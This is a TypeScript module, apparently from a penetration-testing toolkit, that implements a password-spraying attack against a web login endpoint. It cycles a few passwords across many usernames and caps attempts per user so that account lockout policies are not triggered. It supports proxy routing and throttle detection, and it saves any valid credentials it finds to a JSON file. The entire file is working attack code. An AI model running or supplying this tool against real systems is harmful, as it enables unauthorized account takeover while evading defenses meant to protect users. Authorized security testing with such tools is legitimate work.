import { writeArtifact } from "../core/artifacts.js";
import { runCredentials, sprayClassOf, type CredentialCase } from "../strategies/credential.js";

/** Lockout-aware password spray: few passwords across many users instead of
 *  many passwords against one user. Per-user attempt cap, global delay and a
 *  stop-on-lockout per user. Hits classify like cred-brute; the budget is the
 *  point — 3 attempts × 500 users survives a 5-strike policy. */

export interface SprayInput {
  readonly url: string;
  readonly bodyTemplate: string;
  readonly users: readonly string[];
  readonly passwords: readonly string[];
  readonly outputRoot: string;
  /** Attempts per user before moving on (default 3). */
  readonly maxPerUser?: number;
  readonly delayMs?: number;
  readonly proxy?: string;
  readonly timeoutMs?: number;
  readonly contentType?: string;
  readonly headers?: Record<string, string>;
}

export type SprayClass = "ok" | "bad-cred" | "locked" | "throttled" | "captcha" | "error";

export interface SprayHit {
  readonly user: string;
  readonly password: string;
  readonly status: number;
  readonly classification: SprayClass;
  readonly evidence: string;
}

export interface SprayResult {
  readonly tried: number;
  readonly hits: SprayHit[];
  readonly lockedUsers: readonly string[];
  readonly throttled: boolean;
  readonly artifacts: { path: string; bytes: number }[];
}



export const sprayPasswords = async (input: SprayInput): Promise<SprayResult> => {
  const ct = input.contentType ?? (input.bodyTemplate.trim().startsWith("{") ? "application/json" : "application/x-www-form-urlencoded");
  const headers = (): Record<string, string> => ({ "content-type": ct, ...(input.headers ?? {}) });
  const isJson = ct.includes("json");
  const enc = (v: string): string => (isJson ? v : encodeURIComponent(v));
  const perUser = Math.max(1, input.maxPerUser ?? 3);
  const delay = Math.max(0, input.delayMs ?? 250);
  const hits: SprayHit[] = [];
  const lockedUsers: string[] = [];
  let tried = 0;
  let throttled = false;

  // Per user: a few attempts through the shared loop, stopping that user on a valid credential,
  // lockout, captcha or throttle (a throttle ends the whole spray). Semantics are core/verdict's.
  for (const user of input.users) {
    if (throttled) break;
    const budget = input.passwords.slice(0, perUser);
    const { aborted } = await runCredentials(
      budget.map((pass) => ({ user, pass, body: input.bodyTemplate.replaceAll("{USER}", enc(user)).replaceAll("{EMAIL}", enc(user)).replaceAll("{PASS}", enc(pass)) })),
      { url: input.url, headers: headers(), proxy: input.proxy, timeoutMs: input.timeoutMs ?? 10_000, maxBytes: 256 * 1024, delayMs: delay,
        after: (c, r) => {
          tried++;
          const cls = sprayClassOf(c.semantic);
          if (cls === "bad-cred") return "continue";
          hits.push({ user, password: c.pass, status: c.status, classification: cls, evidence: (r?.body ?? "").slice(0, 140).replace(/\s+/g, " ") });
          if (cls === "locked") lockedUsers.push(user);
          if (cls === "throttled") { throttled = true; return "abort"; }
          return "stop";
        } },
    );
    if (aborted) break;
  }
  const body = JSON.stringify({ tried, hits, lockedUsers, throttled }, null, 2);
  const artifact = await writeArtifact(input.outputRoot, "spray.json", body);
  return { tried, hits, lockedUsers, throttled, artifacts: [artifact] };
};
